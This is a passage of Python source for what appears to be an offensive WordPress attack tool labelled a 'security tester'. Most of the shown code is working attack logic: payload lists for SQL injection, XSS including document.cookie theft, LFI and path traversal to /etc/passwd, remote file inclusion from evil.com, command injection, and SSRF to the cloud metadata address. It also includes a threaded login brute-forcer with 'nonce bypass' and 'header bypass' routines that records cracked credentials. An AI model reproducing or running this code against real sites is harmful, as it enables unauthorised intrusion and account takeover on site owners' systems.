                        vulnerabilities.append((param_name, "Error-based"))
                        break
                
                # Check for UNION-based SQLi
                if 'union' in payload.lower() and ('null' in response.text or '1,2,3' in response.text):
                    self.print_result("HIGH", f"Union-based SQL injection detected", 
                                    test_url, f"Parameter: {param_name}", payload, "SQL Injection")
                    vulnerabilities.append((param_name, "Union-based"))
                    break
        
        return vulnerabilities

    def test_xss_advanced(self):
        """Advanced XSS testing with bypass techniques"""
        self.print_test_header("Advanced XSS Tests", "Multiple bypass techniques")
        
        # Find input points
        input_points = self.find_input_points()
        
        if not input_points:
            self.print_result("INFO", "No input points found for XSS testing")
            return
        
        # Test each input point
        tested_points = 0
        vulnerabilities_found = 0
        
        for url, input_name, input_type in input_points[:15]:  # Limit to 15 input points
            tested_points += 1
            
            # Test with different payloads
            payload_results = self.test_input_xss(url, input_name, input_type)
            
            if payload_results:
                vulnerabilities_found += 1
            
            time.sleep(0.1)
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", f"No XSS vulnerabilities found in {tested_points} input points")

    def find_input_points(self):
        """Find all input points on the website"""
        input_points = []
        
        response = self.send_request(self.base_url)
        if not response:
            return input_points
        
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Find search forms
        search_forms = soup.find_all('form', action=lambda x: x and ('search' in x.lower() or 's=' in x))
        for form in search_forms:
            action = form.get('action', '')
            if action:
                if action.startswith('/'):
                    action_url = self.base_url + action
                elif not action.startswith('http'):
                    action_url = self.base_url + '/' + action
                else:
                    action_url = action
                
                # Find search input
                inputs = form.find_all('input', {'type': ['text', 'search']})
                for inp in inputs:
                    name = inp.get('name', '')
                    if name:
                        input_points.append((action_url, name, 'search'))
        
        # Find comment forms
        comment_forms = soup.find_all('form', id=lambda x: x and ('comment' in x.lower() if x else False))
        for form in comment_forms:
            action = form.get('action', '')
            if action:
                if action.startswith('/'):
                    action_url = self.base_url + action
                elif not action.startswith('http'):
                    action_url = self.base_url + '/' + action
                else:
                    action_url = action
                
                # Find comment inputs
                inputs = form.find_all('input', {'type': 'text'})
                textareas = form.find_all('textarea')
                
                for inp in inputs:
                    name = inp.get('name', '')
                    if name and any(term in name.lower() for term in ['comment', 'author', 'email', 'url']):
                        input_points.append((action_url, name, 'comment'))
                
                for textarea in textareas:
                    name = textarea.get('name', '')
                    if name and 'comment' in name.lower():
                        input_points.append((action_url, name, 'comment'))
        
        # Find contact forms
        contact_forms = soup.find_all('form', class_=lambda x: x and ('contact' in x.lower() if x else False))
        for form in contact_forms:
            action = form.get('action', '')
            if action:
                if action.startswith('/'):
                    action_url = self.base_url + action
                elif not action.startswith('http'):
                    action_url = self.base_url + '/' + action
                else:
                    action_url = action
                
                inputs = form.find_all('input', {'type': 'text'})
                for inp in inputs:
                    name = inp.get('name', '')
                    if name:
                        input_points.append((action_url, name, 'contact'))
        
        # Add default search if no forms found
        if not input_points:
            input_points.append((self.base_url + '/', 's', 'search'))
        
        return list(set(input_points))

    def test_input_xss(self, url, input_name, input_type):
        """Test a single input for XSS"""
        vulnerabilities = []
        
        # Advanced XSS payloads with bypass techniques
        payload_groups = [
            # Basic XSS
            [
                '<script>alert("XSS")</script>',
                '<script>alert(1)</script>',
                '<script>alert(document.domain)</script>'
            ],
            
            # Event handlers
            [
                '" onmouseover="alert(\'XSS\')',
                '" onload="alert(\'XSS\')',
                '" onerror="alert(\'XSS\')',
                ' autofocus onfocus="alert(\'XSS\')'
            ],
            
            # Image-based XSS
            [
                '<img src=x onerror=alert("XSS")>',
                '<img src="javascript:alert(\'XSS\')">',
                '<img src=# onmouseover="alert(\'XSS\')">'
            ],
            
            # SVG-based XSS
            [
                '<svg onload=alert("XSS")>',
                '<svg><script>alert("XSS")</script></svg>'
            ],
            
            # Iframe-based XSS
            [
                '<iframe src="javascript:alert(\'XSS\')">',
                '<iframe onload="alert(\'XSS\')">'
            ],
            
            # JavaScript URI
            [
                'javascript:alert("XSS")',
                'JaVaScRiPt:alert("XSS")',
                'javascript:alert(document.cookie)'
            ],
            
            # Encoded XSS
            [
                '&lt;script&gt;alert("XSS")&lt;/script&gt;',
                '%3Cscript%3Ealert(%22XSS%22)%3C/script%3E',
                '&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;alert("XSS")&#x3C;/script&#x3E;'
            ]
        ]
        
        # Test each payload group
        for group_index, payloads in enumerate(payload_groups):
            for payload in payloads:
                # Prepare test data
                test_data = {input_name: payload}
                
                # Send request
                response = self.send_request(url, method="POST", data=test_data)
                
                if not response:
                    continue
                
                # Check if payload is reflected
                if payload in response.text:
                    self.print_result("MEDIUM", f"XSS vulnerability detected", 
                                    url, f"Input: {input_name}", payload, "Cross-Site Scripting")
                    vulnerabilities.append((input_name, "Reflected XSS"))
                    break
                
                # Check for encoded reflection
                encoded_payload = urllib.parse.quote(payload)
                if encoded_payload in response.text:
                    self.print_result("LOW", f"Possible encoded XSS vulnerability", 
                                    url, f"Input: {input_name}", payload, "Cross-Site Scripting")
                    vulnerabilities.append((input_name, "Encoded XSS"))
                    break
        
        return vulnerabilities

    def test_file_inclusion(self):
        """Test for Local/Remote File Inclusion vulnerabilities"""
        self.print_test_header("File Inclusion Tests", "LFI/RFI testing")
        
        # Common LFI/RFI parameters
        lfi_parameters = ['file', 'page', 'template', 'load', 'include', 'path', 'doc', 'document']
        
        # Test each parameter
        for param in lfi_parameters:
            # Test LFI
            lfi_payloads = [
                '../../../../etc/passwd',
                '....//....//....//....//etc/passwd',
                '../../../../etc/hosts',
                '../../../../windows/win.ini',
                '..\\..\\..\\..\\windows\\win.ini'
            ]
            
            for payload in lfi_payloads:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Check for common file contents
                    if 'root:' in response.text or '[extensions]' in response.text or 'localhost' in response.text:
                        self.print_result("HIGH", f"Local File Inclusion vulnerability", 
                                        test_url, f"Parameter: {param}", payload, "File Inclusion")
                        break
            
            # Test RFI
            rfi_payloads = [
                'http://evil.com/shell.txt',
                '\\\\evil.com\\share\\shell.txt',
                'ftp://evil.com/shell.txt'
            ]
            
            for payload in rfi_payloads:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Check for common RFI indicators
                    if 'evil.com' in response.text or '<?php' in response.text:
                        self.print_result("CRITICAL", f"Remote File Inclusion vulnerability", 
                                        test_url, f"Parameter: {param}", payload, "File Inclusion")
                        break
        
        self.print_result("INFO", "File inclusion testing completed")

    def test_directory_traversal(self):
        """Test for Directory Traversal vulnerabilities"""
        self.print_test_header("Directory Traversal Tests", "Path traversal testing")
        
        # Common directory traversal parameters
        traversal_params = ['file', 'path', 'folder', 'dir', 'directory', 'location']
        
        for param in traversal_params:
            traversal_payloads = [
                '../../../etc/passwd',
                '../../../../etc/passwd',
                '..%2f..%2f..%2fetc%2fpasswd',
                '..%252f..%252f..%252fetc%252fpasswd',
                '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
                '..\\..\\..\\windows\\win.ini'
            ]
            
            for payload in traversal_payloads:
                test_url = f"{self.base_url}/?{param}={payload}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Check for file contents
                    if 'root:' in response.text or '[extensions]' in response.text:
                        self.print_result("HIGH", f"Directory Traversal vulnerability", 
                                        test_url, f"Parameter: {param}", payload, "Path Traversal")
                        break
        
        self.print_result("INFO", "Directory traversal testing completed")

    def test_command_injection(self):
        """Test for Command Injection vulnerabilities"""
        self.print_test_header("Command Injection Tests", "OS command execution testing")
        
        # Common command injection parameters
        cmd_params = ['cmd', 'command', 'exec', 'execute', 'ping', 'host', 'ip']
        
        for param in cmd_params:
            cmd_payloads = [
                '; ls',
                '| ls',
                '`ls`',
                '$(ls)',
                '; id',
                '| id',
                '`id`',
                '$(id)',
                '; whoami',
                '| whoami'
            ]
            
            for payload in cmd_payloads:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Check for command output
                    if 'root' in response.text or 'uid=' in response.text or 'total ' in response.text:
                        self.print_result("CRITICAL", f"Command Injection vulnerability", 
                                        test_url, f"Parameter: {param}", payload, "Command Injection")
                        break
        
        self.print_result("INFO", "Command injection testing completed")

    def test_ssrf(self):
        """Test for Server-Side Request Forgery vulnerabilities"""
        self.print_test_header("SSRF Tests", "Server-side request forgery testing")
        
        # Common SSRF parameters
        ssrf_params = ['url', 'link', 'src', 'file', 'path', 'uri', 'request']
        
        for param in ssrf_params:
            ssrf_payloads = [
                'http://127.0.0.1',
                'http://localhost',
                'http://169.254.169.254',
                'http://169.254.169.254/latest/meta-data/',
                'file:///etc/passwd',
                'gopher://127.0.0.1:80/_GET%20/HTTP/1.0'
            ]
            
            for payload in ssrf_payloads:
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Check for internal content
                    if 'root:' in response.text or 'meta-data' in response.text or 'localhost' in response.text:
                        self.print_result("HIGH", f"SSRF vulnerability", 
                                        test_url, f"Parameter: {param}", payload, "Server-Side Request Forgery")
                        break
        
        self.print_result("INFO", "SSRF testing completed")

    def test_idor(self):
        """Test for Insecure Direct Object References"""
        self.print_test_header("IDOR Tests", "Insecure direct object references")
        
        # Test common object IDs
        object_ids = ['1', '2', '3', '10', '100', 'admin', 'test', 'user']
        object_params = ['id', 'user', 'account', 'profile', 'file', 'document']
        
        for param in object_params:
            for obj_id in object_ids:
                test_url = f"{self.base_url}/?{param}={obj_id}"
                response = self.send_request(test_url)
                
                if response and response.status_code == 200:
                    # Look for sensitive information
                    sensitive_patterns = [
                        'email', 'password', 'credit', 'card', 'ssn', 'social',
                        'phone', 'address', 'birth', 'secret', 'private'
                    ]
                    
                    for pattern in sensitive_patterns:
                        if pattern in response.text.lower():
                            self.print_result("HIGH", f"Possible IDOR vulnerability", 
                                            test_url, f"Parameter: {param}, ID: {obj_id}", "", "Insecure Direct Object Reference")
                            break
        
        self.print_result("INFO", "IDOR testing completed")

    def test_csrf(self):
        """Test for Cross-Site Request Forgery vulnerabilities"""
        self.print_test_header("CSRF Tests", "Cross-site request forgery testing")
        
        # Look for forms without CSRF tokens
        response = self.send_request(self.base_url)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        csrf_vulnerable = []
        
        for form in forms:
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            
            # Check for CSRF tokens
            has_csrf = False
            inputs = form.find_all('input')
            for inp in inputs:
                name = inp.get('name', '').lower()
                if any(token in name for token in ['csrf', 'token', 'nonce', '_token']):
                    has_csrf = True
                    break
            
            if not has_csrf and method == 'post':
                csrf_vulnerable.append(action)
        
        if csrf_vulnerable:
            for action in csrf_vulnerable[:5]:
                self.print_result("MEDIUM", f"Form without CSRF protection", 
                                action, "Missing CSRF token", "", "Cross-Site Request Forgery")
        else:
            self.print_result("INFO", "No CSRF vulnerabilities detected")

    def test_brute_force_advanced(self):
        """Advanced brute force attack with multiple techniques"""
        self.print_test_header("Advanced Brute Force", "Multiple authentication attack techniques")
        
        # First, detect login page
        login_url = self.detect_login_page()
        if not login_url:
            self.print_result("INFO", "No login page detected")
            return
        
        # Load enhanced wordlists
        self.load_enhanced_wordlists()
        
        # Run brute force with different techniques
        techniques = [
            self.brute_force_basic,
            self.brute_force_with_nonce,
            self.brute_force_with_headers,
            self.brute_force_with_proxy_rotation
        ]
        
        for technique in techniques:
            try:
                if technique(login_url):
                    break  # Stop if credentials found
            except:
                continue

    def detect_login_page(self):
        """Detect WordPress login page"""
        for login_path in self.wp_paths['login']:
            test_url = self.base_url + login_path
            response = self.send_request(test_url)
            
            if response and response.status_code == 200:
                if 'wp-login' in response.text or 'user_login' in response.text:
                    return test_url
        
        return None

    def load_enhanced_wordlists(self):
        """Load enhanced wordlists"""
        print(f"\n{Fore.YELLOW}[*] Loading enhanced wordlists...{Style.RESET_ALL}")
        
        # Load from files if exist
        wordlist_files = [
            'usernames.txt', 'users.txt', 'username.txt',
            'passwords.txt', 'pass.txt', 'password.txt'
        ]
        
        for file in wordlist_files:
            if os.path.exists(file):
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as f:
                        lines = [line.strip() for line in f if line.strip()]
                        
                        if 'user' in file.lower():
                            self.username_list.extend(lines)
                            print(f"{Fore.GREEN}[+] Loaded {len(lines)} usernames from {file}{Style.RESET_ALL}")
                        elif 'pass' in file.lower():
                            self.password_list.extend(lines)
                            print(f"{Fore.GREEN}[+] Loaded {len(lines)} passwords from {file}{Style.RESET_ALL}")
                except:
                    pass
        
        # Remove duplicates
        self.username_list = list(set(self.username_list))
        self.password_list = list(set(self.password_list))
        
        print(f"{Fore.CYAN}[+] Total: {len(self.username_list)} usernames, {len(self.password_list)} passwords{Style.RESET_ALL}")

    def brute_force_basic(self, login_url):
        """Basic brute force attack"""
        print(f"{Fore.YELLOW}[*] Starting basic brute force...{Style.RESET_ALL}")
        
        # Limit combinations
        max_combinations = min(100, len(self.username_list) * len(self.password_list))
        combinations = []
        
        for username in self.username_list[:10]:
            for password in self.password_list[:10]:
                combinations.append((username, password))
        
        if not combinations:
            return False
        
        print(f"{Fore.CYAN}[*] Testing {len(combinations)} combinations{Style.RESET_ALL}")
        
        found_credentials = []
        
        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            futures = {}
            for username, password in combinations:
                future = executor.submit(self.test_login_combination, login_url, username, password)
                futures[future] = (username, password)
            
            for future in as_completed(futures):
                username, password = futures[future]
                try:
                    success, details = future.result()
                    if success:
                        found_credentials.append((username, password, details))
                        self.print_result("CRITICAL", f"Credentials found: {username}:{password}", 
                                        login_url, details, "", "Authentication Bypass")
                        
                        if self.stop_on_success:
                            executor.shutdown(wait=False)
                            return True
                except:
                    pass
        
        return len(found_credentials) > 0

    def test_login_combination(self, login_url, username, password):
        """Test single login combination"""
        try:
            # Get login page for cookies
            response = self.send_request(login_url)
            if not response:
                return False, "No response"
            
            # Prepare login data
            login_data = {
                'log': username,
                'pwd': password,
                'wp-submit': 'Log In',
                'redirect_to': self.base_url + '/wp-admin/',
                'testcookie': '1'
            }
            
            # Try to extract nonce
            soup = BeautifulSoup(response.text, 'html.parser')
            nonce_input = soup.find('input', {'name': 'wp_nonce'})
            if nonce_input:
                login_data['wp_nonce'] = nonce_input.get('value', '')
            
            # Send login request
            headers = {
                'Referer': login_url,
                'Content-Type': 'application/x-www-form-urlencoded'
            }
            
            login_response = self.send_request(login_url, method="POST", data=login_data, headers=headers)
            
            if not login_response:
                return False, "No login response"
            
            # Check for successful login
            if 'wp-admin' in login_response.headers.get('Location', '') or \
               'wordpress_logged_in' in str(login_response.headers.get('Set-Cookie', '')):
                return True, "Login successful"
            elif 'The password you entered for the username' in login_response.text:
                return False, "Username exists"
            else:
                return False, "Login failed"
                
        except Exception as e:
            return False, f"Error: {str(e)[:50]}"

    def brute_force_with_nonce(self, login_url):
        """Brute force with nonce bypass"""
        print(f"{Fore.YELLOW}[*] Trying nonce bypass...{Style.RESET_ALL}")
        
        # Get login page and extract nonce
        response = self.send_request(login_url)
        if not response:
            return False
        
        soup = BeautifulSoup(response.text, 'html.parser')
        nonce_input = soup.find('input', {'name': 'wp_nonce'})
        
        if not nonce_input:
            print(f"{Fore.YELLOW}[!] No nonce found{Style.RESET_ALL}")
            return False
        
        nonce_value = nonce_input.get('value', '')
        print(f"{Fore.CYAN}[+] Found nonce: {nonce_value[:20]}...{Style.RESET_ALL}")
        
        # Test with nonce
        for username in self.username_list[:5]:
            for password in self.password_list[:5]:
                login_data = {
                    'log': username,
                    'pwd': password,
                    'wp-submit': 'Log In',
                    'redirect_to': self.base_url + '/wp-admin/',
                    'testcookie': '1',
                    'wp_nonce': nonce_value
                }
                
                headers = {
                    'Referer': login_url,
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'X-WP-Nonce': nonce_value
                }
                
                response = self.send_request(login_url, method="POST", data=login_data, headers=headers)
                
                if response and ('wp-admin' in response.headers.get('Location', '') or 
                               'wordpress_logged_in' in str(response.headers.get('Set-Cookie', ''))):
                    self.print_result("CRITICAL", f"Credentials found with nonce bypass: {username}:{password}", 
                                    login_url, "Nonce bypass successful", "", "Authentication Bypass")
                    return True
        
        return False

    def brute_force_with_headers(self, login_url):
        """Brute force with custom headers bypass"""
        print(f"{Fore.YELLOW}[*] Trying header bypass...{Style.RESET_ALL}")
        
        for headers in self.bypass_headers[:5]:  # Try first 5 header sets
            for username in self.username_list[:3]:
                for password in self.password_list[:3]:
                    login_data = {
                        'log': username,
                        'pwd': password,
                        'wp-submit': 'Log In',
                        'redirect_to': self.base_url + '/wp-admin/',
                        'testcookie': '1'
                    }
                    
                    # Add custom headers
                    request_headers = {
                        'Referer': login_url,
                        'Content-Type': 'application/x-www-form-urlencoded'
                    }
                    request_headers.update(headers)
                    
                    response = self.send_request(login_url, method="POST", data=login_data, headers=request_headers)
                    
                    if response and ('wp-admin' in response.headers.get('Location', '') or 
                                   'wordpress_logged_in' in str(response.headers.get('Set-Cookie', ''))):
                        self.print_result("CRITICAL", f"Credentials found with header bypass: {username}:{password}", 
                                        login_url, f"Headers: {headers}", "", "Authentication Bypass")
                        return True
        
        return False

    def brute_force_with_proxy_rotation(self, login_url):
        """Brute force with proxy rotation (stub function)"""
        print(f"{Fore.YELLOW}[*] Proxy rotation not implemented in this version{Style.RESET_ALL}")
        return False

    def generate_report(self):
        """Generate comprehensive TXT report"""
        self.print_test_header("Generating Security Report", "Comprehensive vulnerability report")
        
        # Calculate statistics
        total_vulns = (
            len(self.results["vulnerabilities"]["critical"]) +
            len(self.results["vulnerabilities"]["high"]) +
            len(self.results["vulnerabilities"]["medium"]) +
            len(self.results["vulnerabilities"]["low"])
        )
        
        self.results["statistics"]["vulnerabilities_found"] = total_vulns
        
        if self.results["statistics"]["tests_performed"] > 0:
            success_rate = (self.results["statistics"]["tests_performed"] - total_vulns) / self.results["statistics"]["tests_performed"] * 100
            self.results["statistics"]["success_rate"] = round(success_rate, 2)
        
        # Generate report filename
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        domain = self.base_url.split('//')[-1].split('/')[0].replace('.', '_')
        report_file = os.path.join(self.output_dir, "reports", f"security_report_{domain}_{timestamp}.txt")
        
        try:
            with open(report_file, 'w', encoding='utf-8') as f:
                # Header
                f.write("=" * 100 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT - ULTIMATE EDITION\n")
                f.write("=" * 100 + "\n\n")
                
                # Creator info
                f.write(f"Created by: {self.creator}\n")
                f.write(f"Telegram: {self.telegram}\n")
                f.write(f"Report generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Tool version: WordPress Security Tester v5.0\n\n")
                
                # Target information
                f.write("TARGET INFORMATION\n")
                f.write("-" * 50 + "\n")
                f.write(f"URL: {self.base_url}\n")
                f.write(f"WordPress Detected: {self.results['wordpress_info']['detected']}\n")
                f.write(f"WordPress Version: {self.results['wordpress_info']['version']}\n")
                f.write(f"Scan Date: {self.results['scan_date']}\n\n")
                
                # Executive Summary
                f.write("EXECUTIVE SUMMARY\n")
                f.write("-" * 50 + "\n")
                f.write(f"Total Tests Performed: {self.results['statistics']['tests_performed']}\n")
                f.write(f"Critical Vulnerabilities: {len(self.results['vulnerabilities']['critical'])}\n")
                f.write(f"High Risk Vulnerabilities: {len(self.results['vulnerabilities']['high'])}\n")
                f.write(f"Medium Risk Vulnerabilities: {len(self.results['vulnerabilities']['medium'])}\n")
                f.write(f"Low Risk Vulnerabilities: {len(self.results['vulnerabilities']['low'])}\n")
                f.write(f"Informational Findings: {len(self.results['vulnerabilities']['info'])}\n")
                f.write(f"Security Score: {self.results['statistics']['success_rate']:.1f}%\n\n")
                
                # Critical Vulnerabilities
                if self.results["vulnerabilities"]["critical"]:
                    f.write("CRITICAL VULNERABILITIES\n")
                    f.write("-" * 50 + "\n")
                    for i, vuln in enumerate(self.results["vulnerabilities"]["critical"], 1):
                        f.write(f"{i}. {vuln}\n")
                    f.write("\n")
                
                # High Risk Vulnerabilities
                if self.results["vulnerabilities"]["high"]:
                    f.write("HIGH RISK VULNERABILITIES\n")
                    f.write("-" * 50 + "\n")
                    for i, vuln in enumerate(self.results["vulnerabilities"]["high"], 1):
                        f.write(f"{i}. {vuln}\n")
                    f.write("\n")
                
                # Detailed Test Results
                f.write("DETAILED TEST RESULTS\n")
                f.write("=" * 100 + "\n\n")
                
                # Group results by type
                result_types = {
                    "Authentication Issues": [],
                    "SQL Injection": [],
                    "Cross-Site Scripting": [],
                    "File Inclusion": [],
                    "Information Disclosure": [],
                    "Configuration Issues": []
                }
                
                for entry in self.results["raw_data"]:
                    if entry["level"] in ["CRITICAL", "HIGH", "MEDIUM"]:
                        if "SQL" in entry.get("type", "") or "sql" in entry.get("message", "").lower():
                            result_types["SQL Injection"].append(entry)
                        elif "XSS" in entry.get("type", "") or "xss" in entry.get("message", "").lower():
                            result_types["Cross-Site Scripting"].append(entry)
                        elif "File" in entry.get("type", "") or "file" in entry.get("message", "").lower():
                            result_types["File Inclusion"].append(entry)
                        elif "auth" in entry.get("type", "").lower() or "login" in entry.get("message", "").lower():
                            result_types["Authentication Issues"].append(entry)
                        elif "info" in entry.get("type", "").lower() or "disclosure" in entry.get("message", "").lower():
                            result_types["Information Disclosure"].append(entry)
                        else:
                            result_types["Configuration Issues"].append(entry)
                
                # Write each section
                for section_name, entries in result_types.items():
                    if entries:
                        f.write(f"\n{section_name.upper()}\n")
                        f.write("-" * 50 + "\n")
                        
                        for entry in entries[:20]:  # Limit to 20 entries per section
                            f.write(f"[{entry['timestamp']}] [{entry['level']}] {entry['message']}\n")
                            if entry.get('url'):
                                f.write(f"    URL: {entry['url']}\n")
                            if entry.get('details'):
                                f.write(f"    Details: {entry['details']}\n")
                            if entry.get('payload'):
                                f.write(f"    Payload: {entry['payload'][:100]}\n")
                            f.write("\n")
                
                # WordPress Information
                f.write("\nWORDPRESS INFORMATION\n")
                f.write("-" * 50 + "\n")
                f.write(f"Detected: {self.results['wordpress_info']['detected']}\n")
                f.write(f"Version: {self.results['wordpress_info']['version']}\n")
                
                if self.results['wordpress_info']['paths_found']:
                    f.write("Paths Found:\n")
                    for path in self.results['wordpress_info']['paths_found'][:10]:
                        f.write(f"  - {path}\n")
                f.write("\n")
                
                # Credentials Found
                if hasattr(self, 'found_credentials') and self.found_credentials:
                    f.write("CREDENTIALS FOUND\n")
                    f.write("-" * 50 + "\n")
                    for i, cred in enumerate(self.found_credentials[:10], 1):
                        if isinstance(cred, dict):
                            f.write(f"{i}. Username: {cred.get('username', 'N/A')} | Password: {cred.get('password', 'N/A')}\n")
                        else:
                            f.write(f"{i}. {cred}\n")
                    f.write("\n")
                
                # Recommendations
                f.write("SECURITY RECOMMENDATIONS\n")
                f.write("=" * 100 + "\n\n")
                
                recommendations = [
                    "1. IMMEDIATE ACTIONS REQUIRED:",
                    "   - Change all passwords, especially admin accounts",
                    "   - Update WordPress core to the latest version",
                    "   - Update all plugins and themes",
                    "   - Remove unused plugins and themes",
                    "",
                    "2. CRITICAL SECURITY MEASURES:",
                    "   - Implement Web Application Firewall (WAF)",
                    "   - Enable two-factor authentication",
                    "   - Limit login attempts and implement CAPTCHA",
                    "   - Disable XML-RPC if not needed",
                    "   - Restrict REST API access",
                    "",
                    "3. HARDENING MEASURES:",
                    "   - Implement proper file permissions (755 dirs, 644 files)",
                    "   - Disable directory listing",
                    "   - Remove readme.html, license.txt files",
                    "   - Disable PHP error reporting",
                    "   - Implement security headers",
                    "",
                    "4. MONITORING AND MAINTENANCE:",
                    "   - Regular security scans",
                    "   - Monitor logs for suspicious activity",
                    "   - Regular backups (offsite)",
                    "   - Security plugin installation (Wordfence, Sucuri)",
                    "   - Regular vulnerability assessments",
                    "",
                    "5. ADVANCED PROTECTION:",
                    "   - Implement Content Security Policy (CSP)",
                    "   - Use HTTPS with HSTS",
                    "   - Implement rate limiting",
                    "   - Regular security audits",
                    "   - Employee security training"
                ]
                
                for rec in recommendations:
                    f.write(f"{rec}\n")
                
                # Footer
                f.write("\n" + "=" * 100 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 100 + "\n")
                f.write(f"\nGenerated by: {self.creator}\n")
                f.write(f"Telegram: {self.telegram}\n")
                f.write(f"Report saved to: {report_file}\n")
            
            self.print_result("SUCCESS", f"Report generated successfully", report_file)
            
            # Also save raw data as JSON
            json_file = report_file.replace('.txt', '.json')
            try:
                with open(json_file, 'w', encoding='utf-8') as f:
                    json.dump(self.results, f, indent=4, ensure_ascii=False)
                self.print_result("INFO", f"Raw data saved as JSON", json_file)
            except:
                pass
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating report: {str(e)[:50]}")

    def run_complete_scan(self):
        """Run complete security assessment"""
        self.print_banner()
        
        print(f"{Fore.CYAN}[*] Starting Ultimate WordPress Security Assessment...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[!] This may take several minutes. Press Ctrl+C to stop.{Style.RESET_ALL}\n")
        
        start_time = time.time()
        
        try:
            # Phase 1: Reconnaissance
            self.print_test_header("PHASE 1: RECONNAISSANCE", "Information gathering")
            self.detect_wordpress_advanced()
            
            # Phase 2: Authentication Testing
            self.print_test_header("PHASE 2: AUTHENTICATION TESTING", "Login and authentication bypass")
            self.test_login_bypass()
            self.test_brute_force_advanced()
            
            # Phase 3: Injection Testing
            self.print_test_header("PHASE 3: INJECTION TESTING", "SQL, XSS, and command injection")
            self.test_sql_injection_advanced()
            self.test_xss_advanced()
            self.test_command_injection()
            
            # Phase 4: File Testing
            self.print_test_header("PHASE 4: FILE TESTING", "File inclusion and path traversal")
            self.test_file_inclusion()
            self.test_directory_traversal()
            
            # Phase 5: Other Vulnerabilities
            self.print_test_header("PHASE 5: OTHER VULNERABILITIES", "SSRF, IDOR, CSRF")
            self.test_ssrf()
            self.test_idor()
            self.test_csrf()
            
            # Phase 6: Generate Report
            self.print_test_header("PHASE 6: REPORT GENERATION", "Comprehensive vulnerability report")
            
            # Calculate scan duration
            scan_duration = time.time() - start_time
            self.results["statistics"]["scan_duration"] = round(scan_duration, 2)
            
            # Generate report
            self.generate_report()
            
            # Final summary
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'SCAN COMPLETED SUCCESSFULLY':^70}║")
            print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
            
            total_vulns = (
                len(self.results["vulnerabilities"]["critical"]) +
                len(self.results["vulnerabilities"]["high"]) +
                len(self.results["vulnerabilities"]["medium"])
            )
            
            print(f"{Fore.WHITE}║ Duration: {scan_duration:.1f} seconds{' ' * 49} ║{Style.RESET_ALL}")
            print(f"{Fore.WHITE}║ Tests performed: {self.results['statistics']['tests_performed']}{' ' * 46} ║{Style.RESET_ALL}")
            print(f"{Fore.RED}║ Critical vulnerabilities: {len(self.results['vulnerabilities']['critical'])}{' ' * 42} ║{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}║ High risk vulnerabilities: {len(self.results['vulnerabilities']['high'])}{' ' * 42} ║{Style.RESET_ALL}")
            print(f"{Fore.BLUE}║ Medium risk vulnerabilities: {len(self.results['vulnerabilities']['medium'])}{' ' * 40} ║{Style.RESET_ALL}")
            
            if total_vulns == 0:
                print(f"{Fore.GREEN}║ No critical/high/medium vulnerabilities found{' ' * 28} ║{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}║ TOTAL VULNERABILITIES FOUND: {total_vulns}{' ' * 40} ║{Style.RESET_ALL}")
            
            print(f"{Fore.CYAN}╚{'═' * 70}╝{Style.RESET_ALL}")
            
            print(f"\n{Fore.GREEN}[+] Scan completed! Check the reports directory for detailed results.{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[*] Report location: {os.path.join(self.output_dir, 'reports')}{Style.RESET_ALL}")
            
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
            scan_duration = time.time() - start_time
            self.results["statistics"]["scan_duration"] = round(scan_duration, 2)
            self.generate_report()
            
        except Exception as e:
            self.print_result("CRITICAL", f"Scan error: {str(e)}")
            scan_duration = time.time() - start_time
            self.results["statistics"]["scan_duration"] = round(scan_duration, 2)
            self.generate_report()

    def interactive_menu(self):
        """Interactive menu system"""
        while True:
            print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
            print(f"║{'WORDPRESS SECURITY TESTER v5.0 - ULTIMATE EDITION':^70}║")
            print(f"║{'Created by: @silent_mimi':^70}║")
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.WHITE}1.{Fore.CYAN} Run Complete Security Scan{' ' * 41} ║")
            print(f"║ {Fore.WHITE}2.{Fore.CYAN} Advanced Brute Force Attack{' ' * 40} ║")
            print(f"║ {Fore.WHITE}3.{Fore.CYAN} SQL Injection Testing{' ' * 45} ║")
            print(f"║ {Fore.WHITE}4.{Fore.CYAN} XSS Testing{' ' * 54} ║")
            print(f"║ {Fore.WHITE}5.{Fore.CYAN} File Inclusion Testing{' ' * 45} ║")
            print(f"║ {Fore.WHITE}6.{Fore.CYAN} Authentication Bypass Testing{' ' * 37} ║")
            print(f"║ {Fore.WHITE}7.{Fore.CYAN} WordPress Detection{' ' * 48} ║")
            print(f"║ {Fore.WHITE}8.{Fore.CYAN} Generate Report{' ' * 52} ║")
            print(f"║ {Fore.WHITE}9.{Fore.CYAN} Configure Settings{' ' * 48} ║")
            print(f"║ {Fore.WHITE}10.{Fore.CYAN} View Current Results{' ' * 46} ║")
